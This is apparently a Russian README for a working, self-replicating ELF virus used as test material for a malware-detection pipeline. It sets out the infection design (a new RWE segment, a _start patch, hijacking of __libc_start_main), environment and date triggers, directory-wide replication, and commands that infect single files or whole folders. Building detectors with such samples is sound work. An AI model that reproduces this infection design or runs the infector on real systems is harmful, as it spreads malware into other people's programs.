# virus/ — самореплицирующийся ELF-вирус (демо для пайплайна vulnFuzz)

Рабочий инфектор, а не учебный маркер: freestanding PIC-блоб внедряется в
хост, перехватывает `__libc_start_main` и при срабатывании триггера
**заражает ELF-файлы в текущем каталоге хоста** (цепная репликация).

## Архитектура

```
entry.S   v_entry:   save main -> rdi := &v_wrap -> jmp *__libc_start_main(GOT)
payload.c v_wrap:    3 триггера -> v_payload() -> настоящая main хоста
          v_payload: баннер + /tmp/ndv_VIRUS + v_infect_dir(cwd)
virus.c   v_infect_file_donor:  ELF-парсинг -> поиск call *__libc_start_main
                     через .rela.*(точное имя символа) -> дописывание блоба
                     как новый RWE PT_LOAD -> перенос таблицы phdr ->
                     e8-патч в _start -> конфиг-слот = GOT __libc_start_main
          v_infect_dir: getdents64 -> infect_auto() для каждого ELF
vlib.h    raw-системные вызовы (нет libc — блоб пересаживается в чужие
          бинарили, где своего PLT/GOT у него нет), строки, itoa
util.c    _start(naked) + v_main — утилита `virus`
blob.ld   линкер-скрипт: один плоский RWE-сегмент по 0x1000 (donor-блоб)
```

Ключевые решения:

- **Прозрачность хоста.** Хук подменяет не вызов main, а аргумент
  `__libc_start_main`: `rdi` = адрес `v_wrap`. libc инициализируется
  штатно, envp доходит до обёртки через аргументы main, завершение main —
  обычный `ret` внутрь libc. Без триггера хост работает неотличимо.
- **PIC без релокаций.** Блоб собран `-fPIC`, все ссылки RIP-relative,
  `readelf -r donor.elf` пуст — сырые байты (`objcopy -O binary`)
  пересаживаются по любому vaddr. Хост-specific данные (GOT-адрес
  `__libc_start_main`) инфектор пишет в конфиг-слот в конце блоба.
- **Детект-хвост для vulnFuzz.** Payload живёт только в сегментах, секции
  не добавляются: секционные анализаторы его не видят, но патч `e8` в
  `_start` создаёт CFG-рёбра в адресное пространство вне секций — это и
  есть сигнал для детектора. Маркер повторного заражения: `p_paddr ==
  0x5355524956` ("VIRUS").
- **Триггеры** (покрытие классов мишени): окружение / дата / магия.
  Магия во ВХОДЕ невозможна: pre-main хук не может прочитать stdin, не
  украв его у хоста, поэтому магический триггер — переменная окружения
  `SN_VIRUS_MAGIC`.

## Сборка

```bash
bash build.sh
```

Собирает: `blob.bin` (donor), `donor.elf` (для отладки), `virus`
(утилита-инфектор, freestanding static), `target.vir` (заражённая копия
`../mock_virus/target` — образец для теста). Исполнения заражённого кода
сборка не производит — только статическая самопроверка readelf/objdump.

## Тест (исполняет пользователь)

Репликация заражает **CWD** — работайте в изолированном каталоге:

```bash
mkdir -p /tmp/virlab && cd /tmp/virlab
cp /home/alex/projects/vulnFuzz/virus/target.vir .
cp /home/alex/projects/vulnFuzz/mock_virus/target ./victim

echo "--- триггер B (env-закладка) ---"
SN_MAINT=1 ./target.vir
echo "--- триггер C (logic bomb, подмена даты) ---"
SN_FAKEDAY=1 SN_FAKEMON=9 ./target.vir
echo "--- триггер A (магия окружения) ---"
SN_VIRUS_MAGIC=1 ./target.vir
echo "--- без триггера: хост прозрачен ---"
echo ping | ./target.vir
echo "--- victim заражён репликацией ---"
readelf -l ./victim | grep 5355524956
```

При срабатывании триггера: баннер в stderr, маркер `/tmp/ndv_VIRUS`,
заражение ELF в cwd; затем хост продолжает штатно (stdin, команды
`help/ping/sum/unlock-7A3F` — как у обычного target).

## Утилита

```bash
./virus <elf-file>   # заразить один файл
./virus <dir>        # заразить все подходящие ELF в каталоге
```

## GROUND TRUTH (для сверки с тулзой)

Заражённый бинарь (пример: `../mock_virus/target`):

| Что | Где | Значение |
|---|---|---|
| патч в `_start` | vaddr `0x40046f` (file `0x46f`) | `e8 <rel32> 90` → call v_entry |
| v_entry / начало блоба | новый PT_LOAD | vaddr = bias + align4k(EOF); для target `0x403000` |
| конфиг-слот | blob + `0x1658` | u64 = GOT `__libc_start_main` хоста (для target `0x402fd8`) |
| v_wrap (обёртка main) | blob + `0x2d0` | триггеры -> настоящая main |
| маркер заражения | `p_paddr` нового LOAD | `0x5355524956` |
| триггер B | env | `SN_MAINT=1` |
| триггер C | env-дата | `SN_FAKEDAY=1` + `SN_FAKEMON=9` |
| триггер A | env-магия | `SN_VIRUS_MAGIC` установлена |
| маркер активации | файл | `/tmp/ndv_VIRUS` |

Ограничения демо: x86-64, динамически собранные хосты с
`__libc_start_main@GOTPCREL` в `_start` (стандартный glibc crt0),
файлы до 64 МБ, ELF без seccomp на каталог (репликация нуждается в
openat/getdents64). Не заражает уже заражённые (маркер p_paddr).
